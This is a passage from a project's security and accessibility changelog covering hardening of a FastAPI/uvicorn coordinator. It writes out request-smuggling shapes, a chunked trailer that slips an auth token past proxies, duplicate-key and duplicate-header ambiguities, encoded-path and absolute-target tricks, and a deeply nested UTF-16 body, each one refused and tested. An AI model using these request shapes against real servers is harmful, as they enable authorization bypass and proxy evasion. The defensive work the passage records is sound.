module of this project (a real bug), and any program that merely imports `app`.
`demo_worker.py` imports `app` before httpx so the worker explains too. The Stay Safe page
(under step 2), USER_TODO's signer step and the signed-releases section above now give the
two install commands first.

**Tests** (`tests/test_missing_packages.py`, 74 in all, 35 of them one per tool): every tool
under `python -S` either runs or prints the message, never a traceback (after checking `-S`
really hides httpx); five that need packages really get the message; `release verify` written
as the Stay Safe page writes it; the worker; the bare tools still run bare; a plain `-c` program
importing `app` keeps its traceback; a venv made without packages is told its own `pip`;
in-process: package names that differ (`python-dotenv`, `pyyaml`), "partway" from a function,
the standard-library, own-module, non-locked, non-`ModuleNotFoundError` and other-program
cases stay out of the way, a hook set before `app` still gets other errors, a broken helper
never hides the real error, an unreadable or oversized lock file means no message; and the
lock and code agree: every installed locked package imports under the name the table gives
it, and every outside import in `app/` and `demo_worker.py` is in the table. **28 fail on
0.5.236** with the helper file present but not wired in (all of them without it). 13
deliberate breaks of the fix, **13 of 13 caught** after three tests were added for the three
the first round missed (the standard-library rule hidden behind the lock file, the size cap,
and keeping the previous hook). Also run on Python 3.8: the bare tools still run, `release`
gets the message.

**Limits:** it explains, it doesn't install: `pip` still needs the network and Python's venv
module (`apt install python3-venv` on some Ubuntu images, which the message doesn't mention).
A package missing from `requirements.lock` itself (a new import nobody locked) still shows
the traceback; a test fails first. No GPU involved.

## Boxes drawn over the words don't get past it (0.5.246, `disclaimer-v9`)

Code audit, hundred-and-forty-second pass, the gap 0.5.245 wrote down ("something drawn over the
words"). v1-v8 read the disclaimer's own styles and its parents', never another box on top of
it. Measured in Chromium on the real `mine.html` and `site.css`, scrolled to the end, at 390 and
1440 px (a picture of the disclaimer's box against the plain page's), passing `site_check static`
on 0.5.245:
* `footer::after{content:"";position:absolute;inset:0;background:#0a0908}`: no letter left; the
  same with a 1px box and `box-shadow:0 0 0 9999px`, or with words as its `content`;
* `footer .wrap::before` with `backdrop-filter:blur(8px)`: smeared;
* `body::before{position:fixed;inset:0;backdrop-filter:blur(6px);z-index:9}`: the whole screen
  blurred, the disclaimer with it;
* a fixed bar at the bottom with `z-index:5`: no letter left;
* a fixed consent bar (`<div>`, orange, its own words): the bar's words run through the
  disclaimer's;
* a fixed red bar under the footer: grey on red, 2.3:1; `footer::after` in orange with
  `z-index:-1`: grey on orange, 1.2:1.

**Now:** once the words are found readable, every box that may sit over or under them is listed:
boxes fixed to the screen anywhere on the page (elements, or `::before`/`::after` boxes that
exist because `content` is set), and absolutely placed boxes inside the footer. A box paints when
it has a background, `box-shadow`, `border`/`outline`, `backdrop-filter`, or words or pictures of
its own. Which one is on top is worked out from `z-index` the way the browser stacks layers (the
real `site.css` gives `footer` `position:relative;z-index:1`, so a fixed box with `z-index` auto
is painted *under* its words; measured). Over the words fails; under them fails with words or
pictures of its own, and otherwise its colours join the 4.5:1 contrast floor.

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: covered: <footer>::after is drawn over the words (background:#0a0908 from `footer::after` in /assets/site.css; position:absolute from `footer::after` in /assets/site.css, placed inside the footer). Give it a negative z-index or move it away from the footer (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v9)
    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: too faint to read over <body>::after, which sits behind the words: text #aaa29b on #cc0000 is 2.34:1, needs 4.5:1 (...)

Still passing, measured readable: the same bars in the page's own dark colour under the footer,
a bar fixed along the top (starts and ends within 200px of the top, bottom not pinned, nothing
moves or grows it), `footer::after` with `z-index:-1` in the page colour, a 1px rule line,
`content:none`, `display:none`, an empty box, a sticky bar, a fixed box marked `hidden`.
Leans to "covered": a `z-index` it can't read counts as on top, a tie counts as on top, an
unreadable colour or a background image under the words counts as hidden.

**Not checked:** boxes placed `relative` or `sticky`, absolutely placed boxes outside the footer
(the homepage's orbit drawings are such boxes), negative margins pulling an element over the
footer, a modal `<dialog>`, layers made by `opacity`/`transform`/`filter`/`isolation`, and the
older list.

**Tested:** 90 tests in `tests/test_disclaimer_cover.py` (every measured case, the readable
ones, the layer rules, each way a box paints, boxes that aren't there, `::before` vs `::after`
selectors, bars along the top, rule lines, all 12 real pages). 20 deliberate breaks of the fix:
**19 caught**; one (`::before` and `::after` told apart only by "has a pseudo-element") changes
nothing, because the other pseudo-element left in the selector still fails to match.

## Wide tables a keyboard can scroll (0.5.247, `scroll-keys-v1`)

Found with axe-core 4.14.1 in Chromium at 390 px on 0.5.246 (`scrollable-region-focusable`): on a
phone the eras and open-questions tables on /tokenomics, the threat table and the system diagram on
/litepaper and the colours table on /meme-lab scroll sideways inside `.tablewrap` / `.prose pre`
boxes (`overflow-x:auto`) that hold nothing focusable. Tab never stops there, so someone using a
keyboard or a switch can't scroll them and never sees the columns cut off on the right. The
litepaper's status table holds a link, so Tab already reached it. `a11y_check` passed all five.

**Now:** each box has `tabindex="0"`, `role="region"` and a name (`aria-labelledby` its caption, or
an `aria-label` like "Threat model summary table"), gets the site's one `:focus-visible` ring and
scrolls with the arrow keys (checked in Chromium: 0 to 172-200 px after five presses, page width
still 390). `a11y_check` now fails any element a stylesheet, `<style>` block or `style=""` gives
`overflow`/`overflow-x`/`overflow-y` of `auto` or `scroll` unless it holds something Tab reaches,
or is itself a focusable named region. Print-only rules, `::before`/`::after`, the page itself and
hidden boxes are left out; `var()` is filled in; a selector it can't match is a note. 45 tests in
`tests/test_scroll_keys.py`; 16 of 16 deliberate breaks caught. axe finds nothing on any subpage
now; the homepage's findings are notes for the owner.

## Long words that fit a 320px screen (0.5.248, `long-words-v1`)

Found in Chromium at 320 px wide (WCAG 1.4.10 reflow, the narrowest width pages must work at) on
0.5.247: the GitHub address on /stay-safe ("github.com/turnflockoff/Boatsnhoes.meme", 39
characters) has no place a browser may break a line, so it ran to x=329 in a card ending at
x=300. `body` has `overflow-x:hidden`, so the page couldn't scroll sideways and the end of the
address was cut off. With WCAG's text-spacing override (wider letters, words and lines),
"received." on /meme-thanks was clipped too. `a11y_check` passed both.

**Now:** `/assets/site.css` gives `body` `overflow-wrap:break-word`, so a word too long for its
line breaks inside instead of running off (only then; screenshots of every page at 320, 390 and
1440 px are pixel-identical except /stay-safe at 320 px, where the address wraps onto two lines).
`a11y_check` fails a run of 30 or more characters with no break opportunity (a space, or after
`-`, an en or em dash, `?`, a soft hyphen, a zero-width space or `<wbr>`; measured in Chromium,
which does not break after `/`, `.`, `_`, `=` or `&`) unless a style on it or above it lets it
break inside words, or it sits in a scroll box. `white-space:nowrap` makes its spaces part of
the run; hidden and `.sr-only` text is left out; children of a flex or grid box are separate. It
counts characters, not pixels. 63 tests in `tests/test_long_words.py`; 17 of 17 deliberate breaks
caught.

## Focus rings that survive Windows' contrast themes (0.5.249, `focus-forced-v1`)

Found in Chromium on 0.5.248 with forced colours on (Windows "Contrast themes", emulated with
Playwright's `forcedColors: 'active'`): the form-field rule in `/assets/site.css` removed the
outline (`outline:none`) and drew a `box-shadow` glow and an orange border instead. Forced
colours throw `box-shadow` away and paint every border in one system colour, so on the five
consent and option checkboxes and the text-size slider (/contribute, /meme-lab) focusing changed
**0 pixels**; text fields showed only the caret. With normal colours those checkboxes' only sign
of focus was the glow, 20% orange, about 1.4:1 against the page (WCAG 1.4.11 asks 3:1).
`a11y_check` passed it, because any box-shadow, border colour or background counted as a
replacement.

**Now:** the rule keeps the outline, so form fields get the site's own `:focus-visible` ring
(3px orange) like every link and button, and forced colours paint it in the theme's colour.
Measured by pixel diff of every focusable element before and after focus, on all 12 pages at
390 px: every one changes, with and without forced colours (the honeypot field, `tabindex=-1`,
is the only exception and can't be reached by Tab). `a11y_check` now fails a `:focus` rule that
removes the outline unless what it draws instead survives forced colours (a border thicker than
the element's own at every screen size, an underline on text that has none,
`forced-color-adjust:none`, or an `@media (forced-colors: active)` rule for each selector that
draws an outline, border or underline), fails a ring drawn only with box-shadow under 3:1, and
fails a transparent outline with nothing else drawn. 43 tests in `tests/test_focus_forced.py`;
17 of 17 deliberate breaks caught. The homepage keeps its outlines and passed the same browser
check.

## The worker explains a missing package on Python 3.13 too (0.5.250, `main-file-313-v1`)

Code audit, hundred-and-forty-third pass: **the worker on a newer Python.** Since 0.5.237
(`missing-packages-v1`, above) a tool started without the project's packages prints how to
install them instead of a traceback. On Python 3.13, `python3 demo_worker.py` on a fresh clone
still printed the bare `ModuleNotFoundError: No module named 'httpx'` traceback. CI runs 3.11,
where it passed; Debian 13, Ubuntu 25.04 and Fedora 41 (and newer) ship 3.13 as `python3`.

The cause is a Python change, shown with a five-line script on 3.11, 3.12 and 3.13 side by side:
3.13 removes `__main__.__file__` when a script ends and only then calls `sys.excepthook`, so the
hook couldn't tell the running script was `demo_worker.py` and stayed out of the way (its rule
for any program that isn't ours). `python -m app.<tool>` was never affected: it is recognised by
`__spec__`, which 3.13 keeps.

**Now:** when the main module has no spec and no `__file__`, the hook reads the script's path
off the error's own traceback: the frame running module code (`<module>`) in the main module's
own namespace. A frame that only claims the file name from some other namespace (code run with
`exec`, a module imported under that name) never counts, `python -m somebody.else` never reads
the traceback, and a `__file__` that is still there (3.8 to 3.12) always wins.

**Tests** (10 more in `tests/test_missing_packages.py`, 84 in all): in-process, so CI's 3.11
checks the 3.13 case too: a script with no `__file__` is named from its frame, at load and
partway; another namespace's frame, a script elsewhere, a function frame alone and a `-m`
program are not; a `__file__` still present wins. And the real thing on every `python3.N` on the
machine (3.11, 3.12 and 3.13 here): `-S demo_worker.py --help` from the prototype folder and
from the repo root. Five deliberate breaks of the fix: **5 of 5 caught**. Not checked: Python
3.14 (none here) and macOS or Windows builds of 3.13. *(3.14 checked at 0.5.251, below.)*

## The whole test suite on Python 3.14 (0.5.251, `fresh-python-v1`)

Code audit, hundred-and-forty-fourth pass: **the newest Python.** 0.5.250 named Python 3.14 as
not checked. Fedora 43 already ships 3.14 as `python3`, and other distributions follow, so this
session got CPython 3.14.6 (with `uv`), installed `requirements.lock` into it (it installs
cleanly on 3.14 with every hash checked; nothing changed in the lock) and ran all ~6,800 tests.

**What it found:** no fault in the tools or the worker. 25 tests failed, for two reasons that
were both about the test setup, not the code:

- **23 in `tests/test_missing_packages.py`.** These start each tool with `-S` to act out a fresh
  clone with no packages. Up to 3.13, a venv's Python started with `-S` also forgets it is in a
  venv, so running the tests from a venv was fine. **Python 3.14 recognises the venv while it
  starts, `-S` or not** (shown side by side: `sys.prefix` under `-S` is `/usr` on 3.13 and the
  venv on 3.14). So every tool correctly said "this venv is missing it, install into it", while
  the tests expected the fresh-clone steps (`python3 -m venv .venv`). The message was right for
  where it ran; the test's stand-in for "fresh clone" was wrong on 3.14.
- **2 that drop to the `nobody` account** (`test_secret_files.py`, `test_pycache_prefix.py`) and
  couldn't open a Python kept in a private folder (mode 700). Run from a Python everyone can
  read (`/opt`), both pass on 3.14. Nothing to change.

**Now:** the fresh-clone runs use the Python the venv was made from (`sys._base_executable`),
which is what a volunteer's `python3` really is, so they mean the same thing on every version.
Three new tests: a real venv started with `-S` gets the venv's own `pip` line on 3.14 and the
fresh-clone steps on 3.13 and older, both with the `-S` note and no traceback; the same 3.14
situation faked in-process, so CI's 3.11 guards it; and a check that the fresh-clone runs really
are outside any venv. The per-Python worker test now also covers 3.14 when it is on `PATH`.

**Tests:** `tests/test_missing_packages.py` 88 (was 84), passing on 3.14, 3.13 and 3.11 venvs and
the system 3.13. Two deliberate breaks (the helper back to the venv's Python; the tool ignoring
the venv under `-S`): **2 of 2 caught**. Not checked: macOS or Windows builds of 3.14, Python
3.15 (not released), and anything on a GPU.

## Refusals of our own making printed whole (0.5.252, `own-message-v1`)

Code audit, hundred-and-forty-fifth pass: **messages cut before their fix.** Running the test
suite in parallel (`pytest -n 8`), one test failed that passes alone:
`test_card_lock.py`'s planted-link case. The worker's message was there, but it ended
`...it must be a plain file of yours, not a...`, without the words the test looks for.

**The cause:** when the card lock folder (`~/.local/state/bnh/cards` by default) or a lock
file in it is unsafe, the worker, `repeat_check collect` and `gpu_run` stop and say how to fix
it: `run: chmod 600 <the file> and check it still holds the right key`, `run: chmod 700 <the
folder>`, or `remove it and start the worker again`. Those messages passed through `say()`,
whose 200-character limit is meant for text *from the coordinator*. A message that names the
file twice is longer than that as soon as the home folder is about 30 characters
(`/home/firstname.lastname` and domain accounts are). Shown with a home folder of 38
characters, before the fix:

    Stopped: the card lock file /tmp/.../home/volunteer/.local/state/bnh/cards/card-0.lock
    can be changed by other users; run: chmod 600 /tmp/.../home/volunteer/.local/state/bnh/cards/card-0....

Copied and run, that `chmod` names a file that doesn't exist. Pytest's temporary folders are
longer under `-n` (`popen-gw6/...`), which is why the test only failed there.

**Now:** these three messages keep up to `MAX_OWN_MESSAGE_CHARS` (1,000, in `app/screen.py`)
instead of 200. They are still made safe to print: each path inside is cut at 160 characters
and has ESC, line breaks and right-to-left marks replaced on its own, as before, so a longer
limit keeps more of *our* words without letting anything act on the terminal. Text from the
coordinator keeps the 200 limit.

**Tests:** 14 in `tests/test_own_messages.py`: each of the three tools against each of three
faults (folder others can change, lock file others can change, planted link) with the default
folder in a realistic home folder, checking the message is longer than the old limit and ends
with the whole fix; the printed `chmod` command copied and run, after which the lock works;
a home folder name with ESC codes and a right-to-left mark (nothing gets through); a path over
160 characters (cut on its own, fix kept); and the limit itself. The planted-link test in
`test_card_lock.py` now passes under `pytest -n 8` as well. Five deliberate breaks (each of the
three call sites back to the old limit, the limit set to 200, paths no longer cut on their own):
**5 of 5 caught**. Also looked at: every other `say(str(exc))` in `app/` and the worker; those
quote the coordinator's text or a short reason and keep the 200 limit. Nothing here touches a GPU.

## Request bodies in UTF-16 or UTF-32 refused (0.5.253, `utf8-body-v1`)

Code audit, hundred-and-forty-sixth pass: **what the coordinator's nesting guard can't read.**
The guard (`input-limits-v1`, first pass) counts brackets byte by byte and skips everything
between two `"` bytes. That is right for UTF-8, the only encoding the worker and the tools
send. But FastAPI hands the body to Python's `json.loads` as bytes, and that also reads UTF-16
and UTF-32 when the bytes start with their mark or have zero bytes where they put them. In
those encodings one character can contain a `"` byte: `∀` (U+2200) is `00 22` in UTF-16-LE.

**Found (0.5.252):** this body, about 20 KB in UTF-16, well under the 256 KB limit,

    ["∀", [[[[ ... 10,000 levels ... ]]]], "∀"]

was counted as depth 1 in all six UTF-16/UTF-32 forms, passed the guard, and made the parser
run out of recursion depth. The coordinator still answered 400, but only because FastAPI turns
any parsing error into "There was an error parsing the body"; the guard had not done its job.
And a normal job sent as UTF-16 or UTF-32 was **accepted** (200): the coordinator read those
bytes one way, anything that treats them as UTF-8 (a log reader, a proxy filter) another.

**Fixed:** the body limit middleware now asks `json.detect_encoding` (the same function
`json.loads` uses) how the parser would read the body, and refuses anything but UTF-8 with
`400 request body must be UTF-8 JSON (this one reads as utf-16-le)`. A UTF-8 byte-order mark
is still accepted (some Windows tools add one; it hides nothing). `json_depth` itself now
counts brackets in the text the parser will see, so the guard holds for any future caller
that hands it raw bytes. The worker, `json_file` readers and the hidden-test file loader
already decoded as UTF-8 before counting, so they were never affected.

**Tests:** `tests/test_utf8_body.py`, 30 tests (the counter in every UTF-16/32 form, the
coordinator refusing the deep body and a normal job in each, UTF-8 jobs with emoji and
non-Latin text still accepted, the byte-order mark, deep UTF-8 still refused as nesting, the
refusal logged and rate-limited without its body). 19 fail on 0.5.252. Six deliberate breaks
(middleware check off, counter not re-reading, the mark refused, UTF-32 let through, the
encoding left out of the message, the check moved after the depth count): **6 of 6 caught**.
Also checked on a real uvicorn server: UTF-8 job 200, UTF-16 and UTF-32-LE jobs 400, the deep
UTF-16-LE body 400 with the new message. Not checked: other web servers in front of uvicorn.

## Request bodies with a key written twice, or `NaN`, refused (0.5.254, `strict-body-v1`)

Code audit, hundred-and-forty-seventh pass: **do two readers of the same body see the same
job?** FastAPI reads a request body with Python's `json.loads`, which takes a key written twice
in one object and keeps the *last* copy. Many other readers (Go's standard library, several
proxies and log tools) keep the *first*, and the JSON specification warns that behaviour
differs. The project's own file readers (`app/json_file.py`) and `python -m app.submit send`
already refused a repeated key; the coordinator was the one lenient reader.

**Found (0.5.253), with the test client and a real uvicorn server:**

    POST /v1/jobs  {"task_type":"demo:sha256","payload":"first","payload":"second"}
      -> 200, signed payload "second"

A worker's result with `"result"` twice and a registration with `"worker_id"` twice were read
the same way, and `NaN` in a field the model doesn't use (`{"payload":"x","note":NaN}`) was
accepted although it isn't JSON. (NaN in a number field and lone surrogates were already
refused by the field checks.)

**Fixed:** after the size, encoding and depth checks, the body middleware parses the body
exactly as FastAPI will (`json.loads` on the bytes, so a UTF-8 byte-order mark behaves the
same) with two extra rules: no key twice in one object (compared after escapes are undone,
so `"p\u0061yload"` is `"payload"`) and no `NaN`/`Infinity`/`-Infinity`. Either is
`400 request body is not strict JSON: key 'payload' appears twice in one object; send each key
once`, before any route, token check or ledger write; the key is cut at 40 characters and
anything unprintable shown as `?`. The same key in two different objects, keys that differ in
case, and bodies that aren't JSON at all (still the framework's own answer) are unchanged. The
rule is `strict_problem` in `app/json_limits.py`, standard library only.

**Tests:** `tests/test_strict_body.py`, 35 tests (the rule on repeated, escaped, nested,
listed and byte-order-marked keys, the three constants, what passes and what is left to the
framework, unprintable and long keys; the coordinator refusing a job, hidden test, rig name,
result, enrollment owner and pause reason written twice, with nothing queued, registered,
used up, submitted or paused; normal bodies still going through). 29 fail on 0.5.253 (all 9
coordinator refusals; the other 20 because the rule didn't exist). One older test in
`test_input_limits.py` now expects 400 instead of 422 for a bare `NaN`/`-Infinity` body (still
never a crash). Nine deliberate breaks (middleware check off or inverted, repeats kept
silently, `NaN` let through, key printed raw or uncut, the body decoded differently from
FastAPI, non-JSON refused as "not strict", the repeat raised as a plain error): **9 of 9
caught**. Real uvicorn server: a normal job 200, `payload` twice 400, `p\u0061yload` 400,
`NaN` 400. Not checked: a reverse proxy in front of uvicorn (none set up yet).

## A query parameter or credential header sent twice, refused (0.5.255, `one-value-v1`)

Code audit, hundred-and-forty-eighth pass: the same question as last time, **do two readers
of the same request see the same request?**, asked of the query string and the headers
instead of the body. The web framework (Starlette, under FastAPI) keeps the **last** copy of a
query parameter written twice and the **first** copy of a header sent twice. A proxy, log
reader, limiter or firewall in front of the coordinator may keep the other one (Go's
`Query().Get` keeps the first query copy; many proxies keep the last header).

**Found (0.5.254), with the test client:**

    POST /v1/jobs/next?worker_id=wk-a&worker_id=wk-b    (wk-b's key)  -> 200, leased to wk-b
    GET  /v1/rewards/report?until=10&until=20&sign=true                -> 200, signed [0, 20)
    GET  /v1/operator/health   X-Operator-Token: <right>, X-Operator-Token: <wrong>  -> 200

Anything reading the first query copy saw a request from wk-a and a period ending at 10;
anything reading the last header saw a wrong token let in. The same for `pins` (the model
files a rig says it has), `sign=false&sign=true`, two rigs' keys in `Authorization`, two
`X-Submitter-Token`s and two `Content-Type`s.

**Fixed:** `app/one_value.py` (standard library only) names the first repeat, and the body
middleware refuses the request with `400 ambiguous request: query parameter 'worker_id'
appears twice; send each parameter once` (or `header 'x-operator-token' appears twice; send
it once`) before it reads the body, so before any route, token check or ledger write; a
refused request never counts as a failed login. Query names are read exactly as Starlette
reads them (`p%69ns` is `pins`, `a+b` is `a b`, blank values count), and a strange name is
cut at 40 characters with anything unprintable shown as `?`. Covered headers: `Authorization`,
`X-Operator-Token`, `X-Submitter-Token`, `Content-Type`, `Content-Length` (`Host`, `Origin` and
`Sec-Fetch-Site` already had this rule, `browser-guard-v1`). Left alone on purpose, because
they may honestly come twice: `X-Forwarded-For` from a chain of proxies, `X-Request-ID` that a
proxy adds beside the client's own (it only tags log lines), `Accept` and the like. The worker
and the operator tools send each name once, so nothing changes for them.

**Tests:** `tests/test_one_value.py`, 42 tests (the rule on each covered header, header names
in any case, the same value twice, headers left alone, repeated, escaped, spaced and blank
query names, what passes, strange names, and a check that the rule finds a repeat exactly when
Starlette's own parser does; the coordinator refusing a rig named twice, `pins` twice, two
rigs' keys, two operator tokens either way round, two submitter tokens, two content types,
the report's `since`/`until`/`sign` twice and the ledger page size twice, with nothing leased
or queued; a refusal not counted as a failed login; honest requests and proxy headers still
working; a real uvicorn server with both its HTTP parsers, h11 and httptools, passing both
copies on). 15 fail on 0.5.254. Nine deliberate breaks (guard off, header names not
lower-cased, query names not decoded, blank values dropped, query or headers not checked,
`X-Forwarded-For` treated as single, a strange name shown raw, 422 instead of 400): **9 of 9
caught**. Not checked: a reverse proxy in front of uvicorn (none set up yet).

## A body whose length is given two ways, refused (0.5.256, `one-frame-v1`)

Code audit, hundred-and-forty-ninth pass: the same question as the last two passes, **do two
readers of the same bytes see the same request?**, asked of a request's *edges*: where its body
ends and the next request on the same connection begins. HTTP/1.1 gives a body's length in one
of two ways, `Content-Length: 43` or `Transfer-Encoding: chunked` (pieces, each with its own
length, then a zero-length piece). A request carrying both is the classic "request smuggling"
shape: a proxy in front that trusts `Content-Length` and a server behind it that trusts
`Transfer-Encoding` cut the same bytes into different requests, so bytes the proxy passed on as
body turn into a second request the proxy never checked.

**Found (0.5.255), with a real uvicorn server and raw sockets:**

    h11 parser:       Content-Length: 4 + Transfer-Encoding: chunked   -> 200, read as chunked,
                      connection kept open; a request pipelined after it was answered too
    httptools parser: Transfer-Encoding: gzip, chunked                  -> 200, read as plain JSON
                      (never unzipped)

httptools already refused both headers together, and both parsers already refused
`Transfer-Encoding` twice, `chunked, chunked`, `identity`, a list in `Content-Length` with two
different numbers, and a space before the colon. uvicorn uses httptools when it is installed
(`uvicorn[standard]`, as in `requirements.txt`) and h11 otherwise, so which parser a coordinator
got depended on the machine.

**Fixed:** `app/body_framing.py` (standard library only) names the problem, and the request
middleware in `app/main.py` checks it **first**, before the browser guard, the rate limiter, any
route, token check or ledger write. It answers `400 ambiguous request: both Content-Length and
Transfer-Encoding are set; send only one of them` with `Connection: close`, so uvicorn closes the
connection and nothing after the refused request is read as a request. Also refused: any
`Transfer-Encoding` but plain `chunked` (in any case, spaces around it allowed), the header
twice, and `Transfer-Encoding` on HTTP/1.0 (RFC 9112 section 6.1 calls that framing faulty). A
strange value is shown cut and in printable ASCII. `/health` is not exempt. A refusal uses no
rate-limit bucket and is never counted as a failed login, like the browser guard's (the closed
connection means each try costs a new one). The worker and the operator tools always send a
`Content-Length`, so nothing changes for them. (A plain `chunked` body still worked here until
0.5.258; `length-only-v1`, below, now refuses it with 411.)

**Tests:** `tests/test_body_framing.py`, 31 tests (both headers in any case and order, nine
codings that aren't plain `chunked`, plain `chunked` with spaces and capitals, the header twice,
HTTP/1.0, one length or none passing, a strange value shown safely; through the app: nothing
queued and the connection closed, refused before the rate limiter and the token check, `/health`
not exempt, honest requests still working; a real uvicorn server with h11 and with httptools:
the smuggling shape answered once with 400 and the pipelined job request never read,
`gzip, chunked` refused, plain `chunked` and `Content-Length` requests still answered). 19 fail
on 0.5.255, among them the h11 smuggling test and the httptools `gzip` test. Ten deliberate
breaks (guard off, connection kept open, the both-headers rule dropped, names not lower-cased,
any value containing `chunked` accepted, spaces not trimmed, the HTTP/1.0 rule dropped, a
strange value shown raw, the repeat rule dropped, the check moved behind the rate limiter):
**10 of 10 caught**. Not checked: a real reverse proxy in front of uvicorn (none set up yet;
the fix makes the coordinator refuse the shape whatever is in front), HTTP/2 (uvicorn doesn't
speak it).

## A request path two readers can't route differently (0.5.257, `plain-path-v1`)

Code audit, hundred-and-fiftieth pass. The last four passes asked "do two readers of the same
request see the same request?" of the body, the query string and headers, and where the body
ends. This one asks it of the first line: **the request target, the path a request is for.**

Shown on 0.5.256 with a real uvicorn server and the real coordinator, raw bytes over a socket:

- **Both parsers:** `GET /v1%2Foperator%2Fhealth` reached the operator route (200 with the
  token), because uvicorn decodes `%2F` to `/` before the app sees the path. A proxy in front
  that matches the raw path (Envoy keeps `%2F` as it is by default; any "don't pass
  `/v1/operator/` on from the internet" rule written against the raw path) sees a different
  path from the one served. `/v1/%6Fperator/...` (`%6F` is `o`), `POST /v1/%6Aobs` (queued a
  job) and `/heal%74h` the same.
- **httptools** (uvicorn's default when installed): `POST http://evil.example/v1/jobs` with
  `Host: 127.0.0.1` queued a job. RFC 9112 3.2.2 says that when the target names a host, that
  host is the one meant and the Host header is ignored; uvicorn dropped the `http://evil.example`
  part, so the browser guard checked `127.0.0.1` while a proxy following the RFC saw
  `evil.example`. `/v1/jobs#frag` was taken as `/v1/jobs`. **h11** answered 404 to both.
- Already harmless (404 on both): `..` and `.` names, `//`, `;x=1`, `\`, `%00`.

Fixed (`plain-path-v1`, new `app/plain_path.py`, standard library only). Every path the
coordinator serves is plain: `/`-separated names of letters, digits and `-._~:` (worker and job
ids come from those characters), so no client of ours ever needs anything else. Right after
`one-frame-v1`, before the browser guard, the rate limiter, any route or token check, the
coordinator now answers `400 ambiguous request: ...` to a target that isn't a path starting
with `/`, any `%` escape, a `#` fragment, any other character outside that set, and an empty,
`.` or `..` name (one trailing `/` passes this check; since 0.5.264 the router answers it 404
instead of redirecting, see `no-get-body-v1`). `/health` is not exempt; a refusal uses no
rate-limit bucket and never counts as a failed login; the line is still logged.

httptools drops the `http://host` part and the fragment before the app sees anything, so under
httptools those two can't be caught by the app. **The quick start now starts uvicorn with
`--http h11`** (and the practice-ledger commands too), and the coordinator logs a start-up
warning (`request parser hides part of the target`) when it was started from the `uvicorn`
command without `--http h11` while httptools is installed. With h11 the app sees the whole
target and refuses both.

Tests: 62 in `tests/test_plain_path.py` (plain paths passing, `%` escapes, non-path targets,
fragments, odd characters, empty and dot names, dots inside a name fine, the decoded path used
when a server gives no raw path, a strange target shown safely and cut; the start-up note with
and without `--http h11`, outside the uvicorn command, without httptools; through the app: the
escaped operator path refused, nothing queued, `/health` not exempt, refused before the rate
limiter and the token check, honest requests still working; a real uvicorn server with both
parsers, and with h11 the absolute target, fragment and `//` refused; the quick start naming
`--http h11`). 8 fail on 0.5.256. One older test changed: `test_log_screen.py` sent a hostile
`%`-escaped path and expected 404; it now gets 400 and the line it checks is still logged and
still clean. Thirteen deliberate breaks (guard off, check moved behind the rate limiter, `%`
allowed, the decoded path checked instead of the raw one, the absolute form allowed, dot names
allowed, empty names allowed, `#` allowed, `;` and space allowed, a strange target shown raw,
the note ignoring `--http h11`, the note never given, 422 instead of 400): **13 of 13 caught**.
Not checked: a real reverse proxy in front of uvicorn (none set up yet), and a coordinator
started by a program that runs uvicorn itself with httptools (no warning can see that).

## A request body only with a Content-Length (0.5.258, `length-only-v1`)

Code audit, hundred-and-fifty-first pass. The last five passes asked "do two readers of the
same request see the same request?" of the body, the query string and headers, where the body
ends and the path. This one asks it of **what can come after the body**.

A chunked body (`Transfer-Encoding: chunked`) may end with a *trailer*: more header lines sent
after the last piece of the body. Shown on 0.5.257 with a real uvicorn server and the real
coordinator, raw bytes over a socket:

    POST /v1/jobs                      (no X-Submitter-Token among the headers)
    Transfer-Encoding: chunked
    ...body...
    0
    X-Submitter-Token: <token>         <- sent after the body

    h11 parser:       403 (h11 drops trailer lines)
    httptools parser: 200, job queued  (the trailer line was added to the request's headers)

A proxy in front that checks or strips `X-Submitter-Token` / `X-Operator-Token` among the
headers never sees a token sent this way. With a wrong token among the headers and the right
one after the body, httptools gave 400 (`one-value-v1` saw two copies), so that rule had been
covering half the shape by luck.

httptools reads the whole packet, trailer included, before any coordinator code runs, so the
trailer lines reach the app looking exactly like ordinary headers: nothing inside the app can
tell them apart. Only a chunked body can carry a trailer, and no client of ours sends one.

Fixed (`length-only-v1`, new `app/length_only.py`, standard library only). Right after
`one-frame-v1` (which still answers 400 first to a body whose length is given two ways), before
`plain-path-v1`, the browser guard, the rate limiter, any route or token check, a request with
any `Transfer-Encoding` now gets `411 length required: send the body with a Content-Length
header; ...` with `Connection: close`, so the body is never read and nothing after it on the
connection is read as a request (RFC 9110 15.5.12 lets a server require a length). `/health` is
not exempt; a refusal uses no rate-limit bucket and never counts as a failed login; the line is
still logged. The worker, the operator tools, browsers' ordinary `fetch` and `curl -d` all send a
`Content-Length`; a request with no body needs neither header. `curl -T -` or a script streaming
a body of unknown length now gets 411: save it to a file first.

Tests: 24 in `tests/test_length_only.py` (plain `chunked` in any case, the header name in any
case, other codings, no body / a length / `TE: trailers` passing, a short plain reason; through
the app: nothing queued, 411 with the connection closed, refused before the rate limiter and the
token check, `/health` not exempt, honest requests still working; a real uvicorn server with
both parsers: a token sent only after the body, a second token after the body, a request
pipelined after a chunked one never read, a `Content-Length` request still answered). 9 fail
on 0.5.257 (the 6 real-server ones with both parsers, and the 3 app ones), among them the
httptools trailer test (200, job queued). Two older tests changed: `test_body_framing.py` said
a plain `chunked` body still works (now 411, and a `Content-Length` request after it still
200); `test_input_limits.py` streamed a body past the size limit through the test client, which
sends it chunked (now 411 before any of it is read; a new test calls the size guard directly
so the 413 cut-off for a body that keeps coming is still covered). Seven deliberate breaks
(guard off, header name not lower-cased, only the exact value `chunked` refused, connection
kept open, 400 instead of 411, the reason dropped from the reply, `/health` exempted):
**7 of 7 caught**. Not checked: a real reverse proxy in front of uvicorn (none set up yet), and
trailers under h11 (uvicorn drops them before the app, which is safe, and with this rule no
chunked body gets that far anyway).

## A request head both parsers read the same way (0.5.259, `plain-head-v1`)

Code audit, hundred-and-fifty-second pass. The last six passes asked "do two readers of the
same request see the same request?" of the body, the query string and headers, where the body
ends, the path and what comes after the body. This one asks it of **the rest of the request's
head**: the HTTP version, the Host header, control characters in header values and how
`Content-Length` is spelled (0.5.258 noted the first and third as leads).

A probe sent 31 odd-but-possible request heads to a real uvicorn server with the real
coordinator, raw bytes over a socket, once per parser. Where it mattered (0.5.258):

    request                              h11              httptools
    POST /v1/jobs HTTP/0.9  (+ token)    200, job queued  200, job queued
    POST /v1/jobs HTTP/2.0  (+ token)    200, job queued  200, job queued
    HTTP/1.2, HTTP/3.0                   200, job queued  400
    no Host header                       400              200, job queued
